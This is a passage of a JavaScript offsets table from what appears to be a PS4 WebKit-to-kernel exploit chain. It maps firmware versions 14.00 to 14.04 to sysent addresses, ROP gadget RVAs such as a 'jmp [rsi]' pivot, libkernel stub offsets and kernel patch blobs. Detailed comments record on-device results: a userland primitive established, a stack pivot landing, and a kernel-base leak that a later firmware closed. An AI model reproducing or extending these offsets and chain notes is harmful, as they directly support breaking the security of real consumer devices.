        538: 0x2b420, 539: 0x2b4e0, 544: 0x2bea0, 545: 0x2ca20,
        632: 0x2d080, 633: 0x2d830, 662: 0x2cca0, 663: 0x2c3d0,
        664: 0x2d730, 666: 0x2d530, 669: 0x2bde0,
    },

    // ---- kernel ------------------------------------------------------------
    // sysent base RVA 0x1102b70 is IDENTICAL on 13.50/13.52/14.00 (checked in
    // the 14.00 image two ways: sysent[663].sy_call = rva 0x11ff50 matches the
    // recorded aio-663 entry, and sysent[23].sy_call = rva 0x391ea0 is
    // sys_setuid). 0x1102b70 + 661*0x30 = 0x110a760, so this value is unchanged.
    k_evf_cv:                            0,
    k_sysent_661:                        0x110a760,
    // `ff 26` = jmp qword [rsi]. 13.50's 0x4d6d0 is NOT ff26 on 14.00. Of the
    // 101 ff26 sites in the 14.00 RX segment, none share an RVA with 13.50.
    // 0x170b46 sits inside `66 83 ff 26` = cmp di,0x26 -- a literal immediate,
    // so unlike the 99 that live inside call/jmp rel32 displacements it cannot
    // be disturbed. Fallback: 0x25afb0 (`41 83 ff 26` = cmp r15d,0x26).
    k_jmp_rsi:                           0x170b46,
    kpatch:                              "1400.bin",
};

// ---------------------------------------------------------------------------
// 14.02 -- the console reports this in its User-Agent, and WITHOUT this block
// offsetsFor() returns off=null and chain_afunix.js:305 returns immediately:
//     if (!off) { state("no offsets for this firmware", "bad"); return; }
// That is why a 14.02 console logged "pass=0 fail=0" with no FW-STATUS line at
// all. The missing "patches/1402.bin" message is printed by the safe-mode
// preamble and was never the blocker.
//
// ⛔ EVERY VALUE HERE IS INHERITED FROM 14.00 AND NONE OF IT IS VERIFIED.
//    There is NO 14.02 kernel or module dump in this project. The file named
//    PS4UPDATE1402.PUP is the 14.00 PUP renamed -- it was byte-identical to
//    the 14.00 PUP already on disk, and the kernel it yields states its own
//    identity as J02699045 / r229779/release_branches/release_14.000, sha256
//    506b89df..f3fe, which is 14.00 exactly. See forps4/EXTRACTION_REPORT.md.
//
// kpatch was initially set to "1400.bin" on the assumption that 14.02
// shares 14.00's kernel. ON 2026-11-05 THAT ASSUMPTION WAS REFUTED ON THE
// DEVICE: kern.version reads r230516/release_branches/release_14.020
// (Oct 23 2026) while our only image is r229779/release_14.000
// (Aug 31 2026) -- +737 revisions on a separate branch. kpatch is now
// null, so the chain derives "patches/1402.bin", which does not exist and
// cannot be fired.
//
// ⚠ WHAT PROTECTS THE CONSOLE IS NOT THIS BLOCK, IT IS THE ON-DEVICE GUARD.
//   fw14_patch_kexec.js reads all 27 patch sites first and refuses to write
//   unless every one is uniformly stock or uniformly already patched
//   ("MIXED kernel ... refusing to fire, cold reboot first"). So the device
//   itself decides whether 14.02's kernel matches 14.00 at every site we
//   touch. Let that guard run; do not weaken it.
//
// ORDER OF EVIDENCE TO COLLECT ON A 14.02 CONSOLE, cheapest first:
//   1. does the userland primitive establish?  -> tests the wk_* gadget RVAs
//   2. routeAioImageAnchor()                   -> read-only; 13/13 agreement
//      with low 12 bits 0x754 would confirm "AIO req hd lock" still sits at
//      RVA 0x798754, i.e. one kernel RVA shared with 14.00
//   3. only then the 27-site guard read
// A failure at 1 means WebKit moved and 14.02 modules are required.
// ---------------------------------------------------------------------------
PS4["14.02"] = Object.assign({}, PS4["14.00"], {
    alias_of: "14.00",
    // Object.assign INHERITS kpatch:"1400.bin" from the 14.00 block, so it
    // must be overridden EXPLICITLY, not merely omitted.
    kpatch: null,
    // Why null: kern.version on the device reads
    // r230516/release_14.020, our only image is r229779/release_14.000,
    // so 1400.bin's 27 RVAs do not apply. Leaving it unset makes the
    // chain derive "patches/1402.bin", which does not exist - the stage
    // then reports NOT LOADED and cannot run. That is the desired state.
    fw_status: "state=USERLAND-DEVICE-CONFIRMED-2026-11-05 shares=14.00 "
        + "device=pid=67-webkit@81dce0000-libkernel@81140c000-"
        + "35/35-stubs-seeded-0-rejected-15/15-gadgets-gated-"
        + "stub-scan-50/50-syscall-race-46/46-"
        + "main-thread-pivot-lands-201a19100-exact-pass=5-fail=0 "
        + "webkit=14.00-RVAs-MEASURED-WORKING-on-14.02 "
        + "libkernel=14.00-RVAs-MEASURED-WORKING-on-14.02 "
        + "kernel=DIFFERENT-BUILD-MEASURED-ON-DEVICE-2026-11-05 "
        + "device-kern.version=r230516/release_branches/release_14.020-"
        + "Oct-23-2026-05:24:24 vs our-image=r229779/release_14.000-"
        + "Aug-31-2026 => +737-revisions-and-a-separate-branch "
        + "kpatch=DISABLED-1400.bin-RVAs-ARE-INVALID-HERE "
        + "note=the-27-site-guard-read-is-expected-to-REFUSE-on-this-firmware-"
        + "and-that-is-CORRECT-a-14.020-kernel-image-is-required-before-any-"
        + "kernel-stage-can-run",
});

// ---------------------------------------------------------------------------
// 14.04 -- added 2026-12-03. USERLAND SIDE IS A MEASUREMENT, NOT AN ALIAS GUESS.
//
// Unlike the 14.02 row (which was added blind, off a renamed 14.00 PUP), this
// row rests on the real 14.04 retail PUP, fully unpacked and decrypted:
//   PS4UPDATE.PUP            503,323,648 B  sha256 f3516f61..61cd
//   kernel_1404.elf           20,080,272 B  sha256 b715b501..9c78
//     kern.version: r231040/release_branches/release_14.040  Nov 26 2026 05:25:38
//     build id    : J02702003
//
// WEBKIT -- `مؤكّد`, carried as a MEASUREMENT.
//   libSceNKWebKit.sprx decrypted is BYTE-IDENTICAL on 13.50, 14.00, 14.02 and
//   14.04: all 70,255,992 B, all sha256
//     48fa2ace61dfb4598f171fe9420a0b0f5ad965e124921819929838fc84ea16bb
//   Three of those four were hashed from files on disk in one command; Sony has
//   shipped the same WebKit build for four firmwares. Every wk_* RVA below is
//   therefore the same measured byte sequence it was on 14.00.
//
// LIBKERNEL_WEB -- `مؤكّد`, and this one needed real work.
//   libkernel_web.sprx.dec is 448,824 B on 14.00 / 14.02 / 14.04 but all three
//   hashes DIFFER (14.00 dba818be.., 14.02 b7fd654a.., 14.04 918eb0d9..), so
//   "same hash" was not available as an argument. What settles it:
//     * program headers are identical (LOAD[0] RX file 0x4000..0x54330 ->
//       rva 0x0..0x50330 ; LOAD[2] RW file 0x5c000.. -> rva 0x58000..).
//     * 14.00 -> 14.04 differs in 84 bytes total. 61 of them are in the RX
//       segment, and EVERY ONE sits at rva 0x33c10 or 0x366dc..0x3c0a5 --
//       all below 0x40000.
//     * 60 of those 61 are the build-id digits "699045" -> "702003" inside
//       log-path string literals (W:\Build\J027...\libkernel\pthread\...,
//       "[ScePthread] abort() is called.", "SceCoredumpHandler", ...).
//     * the 61st, rva 0x33c10, is ONE byte of a firmware-version immediate:
//           and eax, 0FFFF0000h / cmp eax, 14000001h  (14.00)
//           and eax, 0FFFF0000h / cmp eax, 14000401h  (14.04)
//       The `and` zeroes the low halfword, both constants carry top halfword
//       0x1400, so the following `jb` takes the same branch for every possible
//       input. Provably not a behaviour change.
//     * the remaining 23 bytes are outside every PT_LOAD (a 16-byte metadata
//       digest and two more build-id strings) plus 2 bytes at rva 0x58011 in RW.
//   Direct byte reads AT the RVAs this table uses, 14.00 vs 14.04:
//       k_pthread_create       rva 0x214d0   SAME
//       k__error               rva 0x25e70   SAME
//       k_pause_mutex_internal rva 0x35d80   SAME
//       k_stubs                              SAME 35/35
//       k_scan window 0x40000..0x50330 (clipped to filesz)  SAME
//   => 0 mismatches among used RVAs. Nothing was carried on faith.
//
// KERNEL -- kpatch is null, deliberately, and must stay null.
//   We DO have the matching 14.04 kernel this time, which is new. But a kernel
//   stage needs a kernel write, and both ends of the 14.02 chain are closed on
//   14.04 (measured in the image, not guessed):
//     * sdma f_attach gained `*(QWORD*)kn_fp == qword_FFFFFFFF8481EBA0`
//     * rt_msg2 (8245BE40 0x1ba -> 8245BDB0 0x1bd) gained bzero(w_tmem,len),
//       which kills the route-socket kernel-base leak
//   There is no patches/1404.bin and nothing may build one until a 14.04 kernel
//   write primitive exists. With kpatch null the chain derives
//   "patches/1404.bin", the fetch fails, and stage 9 reports NOT LOADED. That
//   is the intended state -- do not set this to "1400.bin": 14.00's 27 site
//   RVAs do not hold here (the .text drift 14.02 -> 14.04 alone is
//   {+0:5, -0x40:2, -0x90:17} across the HEN sites).
//
// alias_of "14.00" is what makes the fwk gates pass. See the FW-ALIAS comment
// in chain_afunix.js:303 -- `key` is what the console reports ("14.04") and
// `fwk` is the table we are actually using ("14.00"), so routeAioImageAnchor
// and the other `fwk === "14.00"` branches run instead of silently taking a
// 13.x else-branch.
//
// WHAT THIS ROW IS FOR: reading Sony's 14.04 patches on live hardware through
// the REPL. It buys USERLAND + RECON only. No kernel write, no patch, no
// payload.
// ---------------------------------------------------------------------------
PS4["14.04"] = Object.assign({}, PS4["14.00"], {
    alias_of: "14.00",
    // Object.assign INHERITS kpatch:"1400.bin" from 14.00, so null must be
    // written EXPLICITLY, exactly as the 14.02 row has to.
    kpatch: null,
    fw_status: "state=DEVICE-CONFIRMED-2026-12-03 shares=14.00 "
        + "device=pid=66-uid=1-webkit@80de40000-libkernel@821658000-"
        + "model=DG1101SKF84HV-read-canary-0x1352a11e-write-canary-0x534f4e59-"
        + "restored-15/15-gadgets-gated-35/35-stubs-seeded-0-rejected-"
        + "stub-scan-50/50-307ms-syscall-race-46/46-chain-own-scan-296-stubs-"
        + "max-677-main-thread-pivot-lands-20104c1c0-EXACT-pass=6-fail=0 "
        + "device-kern.version=r231040/release_branches/release_14.040-"
        + "Nov-26-2026-05:25:38 == OUR-IMAGE-EXACTLY-first-time-in-this-project-"
        + "the-device-build-matches-the-kernel-ELF-in-hand "
        + "KBASE-LEAK-MEASURED-DEAD=routeLeakProof-x2-and-routeAioImageAnchor(3)-"
        + "all-rc=0-4104B-13msgs-parseComplete-groom-freed=true-"
        + "routeWasNextSyscall=true-yet-heap=0-image=0-bases=0 => "
        + "rt_msg2-bzero(w_tmem)-CONFIRMED-ON-HARDWARE "
        + "sysctl-allowlist-IDENTICAL-to-14.02-10-open-5-refused "
        + "image=REAL-14.04-PUP-sha256-f3516f61-kernel-b715b501-"
        + "webkit=BYTE-IDENTICAL-to-13.50/14.00/14.02-sha256-48fa2ace-"
        + "70255992B-hashed-from-disk "
        + "libkernel=J02702003-hash-DIFFERS-but-84-bytes-total-60-are-build-id-"
        + "digits-in-log-strings-1-is-a-masked-version-immediate-at-rva-33c10-"
        + "0-mismatches-at-any-used-RVA-35/35-stubs-byte-identical "
        + "kernel=1404-IMAGE-IN-HAND-BUT-NO-BLOB-kpatch-DISABLED "
        + "note=BOTH-ENDS-OF-THE-14.02-CHAIN-ARE-CLOSED-ON-14.04-sdma-f_attach-"
        + "gained-a-kn_fp-check-and-rt_msg2-gained-bzero(w_tmem)-so-the-kbase-"
        + "leak-is-patched=>USERLAND-AND-RECON-ONLY-this-row-exists-to-READ-"
        + "the-patches-live-not-to-exploit-them",
});

export function offsetsFor(uaString) {
    const m = (uaString || "").match(
        /PlayStation\s*(?:\(R\)|®)?\s*4(?:\s*Pro)?\s*[\/\s(]*(\d+)\.(\d+)/i);
    if (!m) return { key: null, off: null };

    const key = m[1] + "." + parseInt(m[2], 16).toString(16).padStart(2, "0");
    return { key, off: PS4[key] || null };
}
